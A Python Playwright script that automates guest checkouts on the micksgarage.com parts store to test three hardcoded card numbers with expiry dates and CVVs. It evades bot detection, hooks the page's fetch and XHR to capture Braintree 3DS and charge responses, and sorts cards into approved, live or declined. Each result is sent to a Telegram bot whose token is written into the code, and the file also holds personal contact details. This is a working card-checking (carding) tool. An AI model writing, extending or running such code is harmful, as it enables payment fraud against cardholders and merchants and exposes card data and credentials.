#!/usr/bin/env python3
# ============================================================
#  micks_test.py — v33 — 3DS-aware poll + robust guest
# ============================================================

import os
import json
import time
import asyncio
import httpx
from playwright.async_api import async_playwright

MICKS_URL = "https://www.micksgarage.com"
BASKET_URL = "https://www.micksgarage.com/basket/jfkwlhc79wazxwyuhxrp3"

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

TEST_CARDS = [
    "4400669471785006|01|2027|671",
    "5380703659037384|07|2028|236",
    "5129030000131674|08|2027|439",
]

CUSTOMER = {
    "first_name": "Wafa",
    "last_name": "Bro",
    "email": "wafabro680@gmail.com",
    "confirm_email": "wafabro680@gmail.com",
    "phone": "2013887682",
    "address1": "W45",
    "address2": "W35",
    "address3": "W45",
    "town": "Carifnia",
    "county": "W45",
    "postcode": "W45 E56",
}

BLOCK_DOMAINS = [
    "google-analytics.com", "googletagmanager.com", "doubleclick.net",
    "facebook.net", "facebook.com", "tiktok.com", "klaviyo.com",
    "clarity.ms", "bing.com", "bat.bing.com", "hotjar.com",
    "cloudflareinsights.com", "wonderpush.com", "cookie-script.com",
    "youtube.com", "ytimg.com", "googleadservices.com",
]

captured = {
    "payment_method_token": None,
    "nonce": None,
    "lookup_response": None,
    "charge_response": None,
    "redirect_url": None,
}


def log(msg):
    print(f"[MICKS] {msg}", flush=True)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


INIT_SCRIPT = """
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
Object.defineProperty(navigator, 'languages', {get: () => ['en-GB', 'en']});
Object.defineProperty(navigator, 'platform', {get: () => 'Win32'});

window.__micksCaptured = {
    requests: [],
    charge_response: null,
    lookup_response: null,
    nonce: null,
    payment_method_token: null,
};

const _record = (type, method, url, body, status, response) => {
    try {
        window.__micksCaptured.requests.push({
            ts: Date.now(), type, method, url: url.substring(0, 300),
            body: body ? String(body).substring(0, 3000) : null,
            status, response: response ? String(response).substring(0, 3000) : null,
        });
        if (url.includes('/three_d_secure/lookup') && response) {
            window.__micksCaptured.lookup_response = response;
            try {
                const j = JSON.parse(response);
                if (j.paymentMethod) window.__micksCaptured.nonce = j.paymentMethod.nonce;
            } catch(e){}
        }
        if (url.includes('guestbraintreepostpayment') && response) {
            window.__micksCaptured.charge_response = response;
            try {
                const j = JSON.parse(response);
                window.__micksCaptured.payment_method_token = j.PaymentMethodToken;
            } catch(e){}
        }
    } catch(e) {}
};

const _origFetch = window.fetch;
window.fetch = function(...args) {
    const url = typeof args[0] === 'string' ? args[0] : (args[0] && args[0].url) || '';
    const method = (args[1] && args[1].method) || 'GET';
    const body = (args[1] && args[1].body) || null;
    return _origFetch.apply(this, args).then(async res => {
        let text = '';
        const ct = res.headers.get('content-type') || '';
        if (ct.includes('json') || ct.includes('text')) {
            try { const clone = res.clone(); text = await clone.text(); } catch(e){}
        }
        _record('FETCH', method, url, body, res.status, text);
        return res;
    });
};

const _origXHR = window.XMLHttpRequest;
function _XHR() {
    const xhr = new _origXHR();
    const open = xhr.open;
    const send = xhr.send;
    xhr.open = function(method, url) {
        xhr.__url = url;
        xhr.__method = method;
        return open.apply(xhr, arguments);
    };
    xhr.send = function(body) {
        xhr.addEventListener('load', function() {
            try {
                _record('XHR', xhr.__method || 'GET', xhr.__url || '', body || null, xhr.status, xhr.responseText);
            } catch(e){}
        });
        return send.apply(xhr, arguments);
    };
    return xhr;
}
window.XMLHttpRequest = _XHR;
"""


def _get_charge_dict():
    cr = captured.get("charge_response")
    if isinstance(cr, dict):
        return cr
    return {}


def find_charge_in_page_data(page_data):
    if not page_data:
        return None
    cr_raw = page_data.get("charge_response")
    if cr_raw:
        try:
            return json.loads(cr_raw) if isinstance(cr_raw, str) else cr_raw
        except Exception:
            pass
    reqs = page_data.get("requests") or []
    for r in reversed(reqs):
        url = (r.get("url") or "").lower()
        if "guestbraintreepostpayment" in url and r.get("response"):
            try:
                return json.loads(r["response"])
            except Exception:
                pass
    return None


def detect_3ds_in_progress(page_data):
    """True if we've hit 3DS challenge but no charge yet."""
    if not page_data:
        return False
    reqs = page_data.get("requests") or []
    for r in reversed(reqs[-10:]):
        url = (r.get("url") or "").lower()
        if ("cardinalcommerce" in url or "centinelapi" in url or
            "3ds" in url or "three_d_secure" in url and "lookup" not in url):
            return True
    return False


def extract_result(charge: dict, page_data: dict = None) -> tuple:
    status = error_code = error_msg = None
    source = "none"

    if isinstance(charge, dict) and charge:
        status = charge.get("Status")
        err = charge.get("ErrorDetails") or {}
        error_code = err.get("ErrorCode")
        error_msg = err.get("ErrorMessage")
        source = "charge"

        if not error_msg:
            pr = charge.get("PaymentResponse") or {}
            if pr.get("ProviderStatus"):
                error_msg = pr.get("ProviderStatus")
                source = "charge.PaymentResponse"

        if not error_msg:
            tds = charge.get("ThreeDSecureResponse")
            if tds:
                if isinstance(tds, dict):
                    error_msg = tds.get("ErrorMessage") or tds.get("StatusMessage") or str(tds)[:200]
                else:
                    error_msg = str(tds)[:200]
                source = "charge.ThreeDSecureResponse"

    if page_data and not error_msg:
        reqs = page_data.get("requests") or []
        for r in reversed(reqs):
            url = (r.get("url") or "").lower()
            if "guestbraintreepostpayment" in url and r.get("response"):
                try:
                    j = json.loads(r["response"])
                    if status is None:
                        status = j.get("Status")
                    e = j.get("ErrorDetails") or {}
                    if error_code is None:
                        error_code = e.get("ErrorCode")
                    if not error_msg:
                        error_msg = e.get("ErrorMessage")
                    source = "requests_fallback"
                    break
                except Exception:
                    pass

    return status, error_code, error_msg, source


def classify_micks(status, error_code, error_msg):
    msg = (error_msg or "").lower()
    ec = error_code or 0
    if status == 1:
        return "CHARGE — approved"
    if ec == 0 and "three_d_secure" in msg:
        return "DECLINED — 3DS Failed"
    if ec == 1011 or "fraudulent" in msg:
        return "DECLINED — Fraud Rejected"
    if ec == 2044 or "call issuer" in msg:
        return "DECLINED — Call Issuer"
    if "insufficient" in msg:
        return "LIVE — Insufficient Funds"
    if "gateway rejected" in msg:
        return f"DECLINED — Gateway: {error_msg[:80]}"
    if status == 2:
        return f"DECLINED — {error_msg or 'Declined'}"
    return f"ERROR — {error_msg or f'Status {status}'}"


async def test_card(page, card_full, card_index, total_cards):
    start_time = time.time()

    for k in ("payment_method_token", "nonce", "lookup_response", "charge_response", "redirect_url"):
        captured[k] = None

    cc, mm, yy, cvv = card_full.split("|")
    exp = f"{mm}/{yy[-2:]}"

    await tg_send_text(f"💳 Card {card_index}/{total_cards}: {cc[-4:]} — start")
    log(f"testing card {card_index}/{total_cards}: {cc[-4:]}")

    # STEP 0: OPEN BASKET
    log("opening basket")
    try:
        await page.goto(BASKET_URL, wait_until="commit", timeout=120000)
    except Exception as e:
        log(f"goto basket err: {e}")
    try:
        await page.wait_for_load_state("domcontentloaded", timeout=30000)
    except Exception:
        pass
    await page.wait_for_timeout(2000)

    try:
        for sel in ['button:has-text("ACCEPT ALL")', 'button:has-text("Accept All")', 'button:has-text("Accept")']:
            btn = page.locator(sel).first
            if await btn.count() > 0:
                await btn.click()
                await page.wait_for_timeout(500)
                break
    except Exception:
        pass

    # STEP 0.5: SHIPPING → ISLE OF MAN
    log("changing shipping to Isle of Man")
    try:
        change_btn = page.locator('a:has-text("Change Shipping Country"), button:has-text("Change Shipping Country")').first
        if await change_btn.count() > 0:
            await change_btn.click()
            await page.wait_for_timeout(1200)

        selected = await page.evaluate("""() => {
            const sels = document.querySelectorAll('select');
            for (const s of sels) {
                if (s.name && s.name.toLowerCase().includes('phone')) continue;
                if (s.id && s.id.toLowerCase().includes('phone')) continue;
                for (const o of s.options) {
                    if (o.text.includes('Isle of Man')) {
                        s.value = o.value;
                        s.dispatchEvent(new Event('change', {bubbles: true}));
                        return true;
                    }
                }
            }
            return false;
        }""")
        if selected:
            log("✓ Isle of Man selected (shipping)")
        await page.wait_for_timeout(1000)

        confirm = page.locator('button:has-text("Confirm"), button:has-text("Save"), button:has-text("Update")').first
        if await confirm.count() > 0:
            await confirm.click()
            await page.wait_for_timeout(1200)
    except Exception as e:
        log(f"shipping change err: {e}")

    await page.wait_for_timeout(800)

    # STEP 1: CHECKOUT → GUEST (wait for button, more selectors)
    log("clicking Checkout")
    try:
        checkout_btn = page.locator('button:has-text("Checkout"), a:has-text("Checkout"), button:has-text("Secure Checkout")').first
        try:
            await checkout_btn.wait_for(state="visible", timeout=8000)
            await checkout_btn.click()
        except Exception:
            pass
    except Exception:
        pass

    await page.wait_for_timeout(2000)

    log("clicking Guest Checkout")
    guest_clicked = False
    for sel in [
        'button:has-text("Guest Checkout")',
        'button:has-text("Guest checkout")',
        'button:has-text("GUEST CHECKOUT")',
        'button:has-text("Continue as Guest")',
        'a:has-text("Guest Checkout")',
        'a:has-text("Continue as Guest")',
        'div[role="button"]:has-text("Guest")',
    ]:
        try:
            btn = page.locator(sel).first
            if await btn.count() > 0:
                await btn.click()
                guest_clicked = True
                log(f"✓ guest via {sel}")
                break
        except Exception:
            continue

    if not guest_clicked:
        try:
            found = await page.evaluate("""() => {
                const all = document.querySelectorAll('button, a, div[role="button"], span');
                for (const el of all) {
                    const t = (el.innerText || '').toLowerCase();
                    if (t.includes('guest') && (t.includes('checkout') || t.includes('continue'))) {
                        el.scrollIntoView();
                        el.click();
                        return true;
                    }
                }
                return false;
            }""")
            if found:
                guest_clicked = True
                log("✓ guest via JS scan")
        except Exception:
            pass

    if not guest_clicked:
        # screenshot for diagnosis
        try:
            await page.screenshot(path=f"/tmp/micks_guest_fail_{card_index}.png", full_page=False)
        except Exception:
            pass
        log("❌ Guest Checkout not found")
        await tg_send_text(f"💳 Card {card_index}: Guest Checkout not found (screenshot saved)")
        return ("GUEST_CHECKOUT_NOT_FOUND", time.time() - start_time)

    await page.wait_for_timeout(2000)

    # STEP 2: FILL FORM
    log("filling form")

    async def fill_by_id(elem_id, value):
        try:
            loc = page.locator(f'#{elem_id}').first
            if await loc.count() > 0:
                await loc.scroll_into_view_if_needed()
                await loc.click()
                await page.wait_for_timeout(50)
                await loc.fill("")
                await page.wait_for_timeout(40)
                await loc.type(value, delay=12)
                await page.wait_for_timeout(50)
                log(f"✓ filled #{elem_id}")
                return True
        except Exception:
            pass
        return False

    await fill_by_id('guest-first-name-input', CUSTOMER['first_name'])
    await fill_by_id('guest-last-name-input', CUSTOMER['last_name'])
    await fill_by_id('guest-email-input', CUSTOMER['email'])
    await fill_by_id('guest-confirm-email-input', CUSTOMER['confirm_email'])
    await fill_by_id('guest-phone-input', CUSTOMER['phone'])

    await fill_by_id('delivery-address-1', CUSTOMER['address1'])
    await fill_by_id('delivery-address-2', CUSTOMER['address2'])
    await fill_by_id('delivery-address-3', CUSTOMER['address3'])
    await fill_by_id('delivery-town', CUSTOMER['town'])
    await fill_by_id('delivery-county', CUSTOMER['county'])
    await fill_by_id('delivery-post-code', CUSTOMER['postcode'])

    # Country → Isle of Man
    try:
        selected = await page.evaluate("""() => {
            const sels = document.querySelectorAll('select');
            for (const s of sels) {
                if (s.name && s.name.toLowerCase().includes('phone')) continue;
                if (s.id && s.id.toLowerCase().includes('phone')) continue;
                for (const o of s.options) {
                    if (o.text.includes('Isle of Man')) {
                        s.value = o.value;
                        s.dispatchEvent(new Event('change', {bubbles: true}));
                        return true;
                    }
                }
            }
            return false;
        }""")
        if selected:
            log("✓ checkout country = Isle of Man")
            await page.wait_for_timeout(400)
    except Exception as e:
        log(f"checkout country err: {e}")

    # STEP 3: CLICK "Card"
    log("clicking Card option")
    try:
        await page.locator('.braintree-option__card').first.click(timeout=5000)
        log("✓ Card clicked")
    except Exception as e:
        log(f"⚠ .braintree-option__card err: {e}")

    await page.wait_for_timeout(1500)

    # STEP 4: FILL CARD
    log("filling card via iframes")

    async def fill_braintree_field(field_name, value, label):
        try:
            fl = page.frame_locator(f'iframe[name="braintree-hosted-field-{field_name}"]')
            inp = fl.locator('input').first
            await inp.wait_for(state="visible", timeout=6000)
            await inp.click(timeout=3000)
            await page.wait_for_timeout(150)
            await inp.fill("")
            await page.wait_for_timeout(60)
            await inp.type(value, delay=25)
            await page.wait_for_timeout(150)
            log(f"✓ {label}")
            return True
        except Exception as e:
            log(f"⚠ {label} frame_locator failed: {e}")

        try:
            fl = page.frame_locator(f'iframe[id^="braintree-hosted-field-{field_name}"]')
            inp = fl.locator('input').first
            await inp.wait_for(state="visible", timeout=3000)
            await inp.click(timeout=2000)
            await inp.fill("")
            await inp.type(value, delay=25)
            log(f"✓ {label} (id fallback)")
            return True
        except Exception as e:
            log(f"⚠ {label} id fallback failed: {e}")

        for frame in page.frames:
            if field_name in frame.url.lower() or "braintree" in frame.url.lower():
                try:
                    inp = frame.locator('input').first
                    if await inp.count() > 0:
                        await inp.click(timeout=2000)
                        await inp.fill("")
                        await inp.type(value, delay=25)
                        log(f"✓ {label} (frame scan)")
                        return True
                except Exception:
                    continue

        log(f"⚠ {label} not found")
        return False

    await fill_braintree_field("number", cc, "CardNumber")
    await fill_braintree_field("expiration", exp, "Expiration")
    await fill_braintree_field("cvv", cvv, "CVV")

    await page.wait_for_timeout(800)

    # STEP 5: TERMS
    log("checking terms")
    try:
        checkboxes = page.locator('input[type="checkbox"]')
        cb_count = await checkboxes.count()
        for i in range(cb_count):
            cb = checkboxes.nth(i)
            try:
                label_txt = await cb.evaluate("""(el) => {
                    let txt = '';
                    if (el.labels && el.labels.length) txt = el.labels[0].innerText;
                    if (!txt && el.parentElement) txt = el.parentElement.innerText;
                    return (txt || '').toLowerCase();
                }""")
                if any(k in label_txt for k in ['terms', 'condition', 'agree', 'accept', 'policy']):
                    is_checked = await cb.is_checked()
                    if not is_checked:
                        await cb.scroll_into_view_if_needed()
                        await cb.click(force=True)
                        await page.wait_for_timeout(400)
                    log("✓ terms checked")
                    break
            except Exception:
                continue
    except Exception as e:
        log(f"terms err: {e}")

    # STEP 6: PLACE ORDER
    log("clicking Place Order")

    async def click_place_order():
        try:
            place_btn = page.locator('#cardSubmission').first
            if await place_btn.count() > 0:
                await place_btn.scroll_into_view_if_needed()
                await place_btn.click()
                log("✓ Place Order clicked")
                return True
        except Exception as e:
            log(f"place order err: {e}")
        return False

    await click_place_order()

    # STEP 7: ADAPTIVE POLL — 1s ticks; extend to 90s if 3DS detected
    log("polling (adaptive 1s ticks)...")
    charge = None
    page_data = None
    retried = False
    extended = False
    max_ticks = 25
    i = 0
    while i < max_ticks:
        await page.wait_for_timeout(1000)
        i += 1
        try:
            page_data = await page.evaluate("() => window.__micksCaptured || null")
            found = find_charge_in_page_data(page_data)
            if found:
                charge = found
                captured["charge_response"] = found
                log(f"✓ charge at {i}s")
                break

            # 3DS detected — extend window, poll up to 90s total
            if not extended and i >= 5 and detect_3ds_in_progress(page_data):
                extended = True
                max_ticks = 90
                log(f"↻ 3DS in progress at {i}s — extending poll to 90s")

            if not retried and i == 3:
                retried = True
                log("⚠ no charge after 3s — retrying Place Order")
                await click_place_order()

            if page_data and page_data.get("lookup_response") and not captured["lookup_response"]:
                lr = page_data["lookup_response"]
                captured["lookup_response"] = json.loads(lr) if isinstance(lr, str) else lr
        except Exception:
            pass

    if charge:
        await page.wait_for_timeout(600)

    elapsed = time.time() - start_time

    if not charge:
        # If we saw 3DS but no charge back — that IS the 3DS-fail signal
        if detect_3ds_in_progress(page_data):
            result = "DECLINED — 3DS Failed (challenge stalled)"
            log(f"CARD {card_index}: {result} ({elapsed:.1f}s)")
            await tg_send_text(
                f"💳 Card {card_index}/{total_cards}: {cc[-4:]} → {result}\n"
                f"Time: {elapsed:.1f}s | 3DS detected, no charge callback"
            )
            return (result, elapsed)

        last_urls = []
        try:
            reqs = (page_data or {}).get("requests") or []
            last_urls = [r.get("url", "")[:80] for r in reqs[-5:]]
        except Exception:
            pass
        result = "NO_RESPONSE — timeout"
        log(f"CARD {card_index}: {result} ({elapsed:.1f}s) last_reqs={last_urls}")
        await tg_send_text(
            f"💳 Card {card_index}/{total_cards}: {cc[-4:]} → {result}\n"
            f"Time: {elapsed:.1f}s | last_reqs: {last_urls}"
        )
        return (result, elapsed)

    status, ec, emsg, source = extract_result(charge, page_data)
    result = classify_micks(status, ec, emsg)
    log(f"CARD {card_index} RESULT: {result} ({elapsed:.1f}s) src={source}")

    await tg_send_text(
        f"💳 Card {card_index}/{total_cards}: {cc[-4:]} → {result}\n"
        f"Status: {status} | ErrorCode: {ec} | Time: {elapsed:.1f}s | src: {source}\n"
        f"Msg: {(emsg or '')[:150]}"
    )

    return (result, elapsed)


async def main():
    await tg_send_text(f"🚀 Micks v33 — 3DS-aware poll")
    log("start")

    results = []

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox", "--disable-setuid-sandbox",
                "--disable-dev-shm-usage", "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=1280,900",
            ],
        )
        try:
            for idx, card in enumerate(TEST_CARDS, 1):
                ctx = await browser.new_context(
                    user_agent=(
                        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                        "AppleWebKit/537.36 (KHTML, like Gecko) "
                        "Chrome/139.0.0.0 Safari/537.36"
                    ),
                    viewport={"width": 1280, "height": 900},
                    locale="en-GB",
                    timezone_id="Europe/London",
                    extra_http_headers={"Accept-Language": "en-GB,en;q=0.9"},
                )
                await ctx.add_init_script(INIT_SCRIPT)

                async def block_analytics(route):
                    url = route.request.url
                    for d in BLOCK_DOMAINS:
                        if d in url:
                            await route.abort()
                            return
                    await route.continue_()

                await ctx.route("**/*", block_analytics)
                page = await ctx.new_page()

                async def on_response(resp):
                    url = resp.url
                    try:
                        if "api.braintreegateway.com" in url and "/three_d_secure/lookup" in url:
                            txt = await resp.text()
                            try:
                                j = json.loads(txt)
                                captured["lookup_response"] = j
                                pm = j.get("paymentMethod", {})
                                captured["nonce"] = pm.get("nonce")
                            except Exception:
                                pass
                        if "guestbraintreepostpayment" in url:
                            txt = await resp.text()
                            try:
                                j = json.loads(txt)
                                captured["charge_response"] = j
                            except Exception:
                                pass
                    except Exception:
                        pass

                page.on("response", on_response)

                try:
                    result, elapsed = await test_card(page, card, idx, len(TEST_CARDS))
                    results.append((card[-4:], result, elapsed))
                except Exception as e:
                    log(f"card {idx} exception: {e}")
                    results.append((card[-4:], f"EXCEPTION: {e}", 0.0))

                try:
                    await ctx.close()
                except Exception:
                    pass

            lines = ["=== FINAL SUMMARY ==="]
            for last4, result, elapsed in results:
                lines.append(f"• {last4}: {result} ({elapsed:.1f}s)")
            summary = "\n".join(lines)
            log(summary)
            await tg_send_text(summary)

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


if __name__ == "__main__":
    asyncio.run(main())
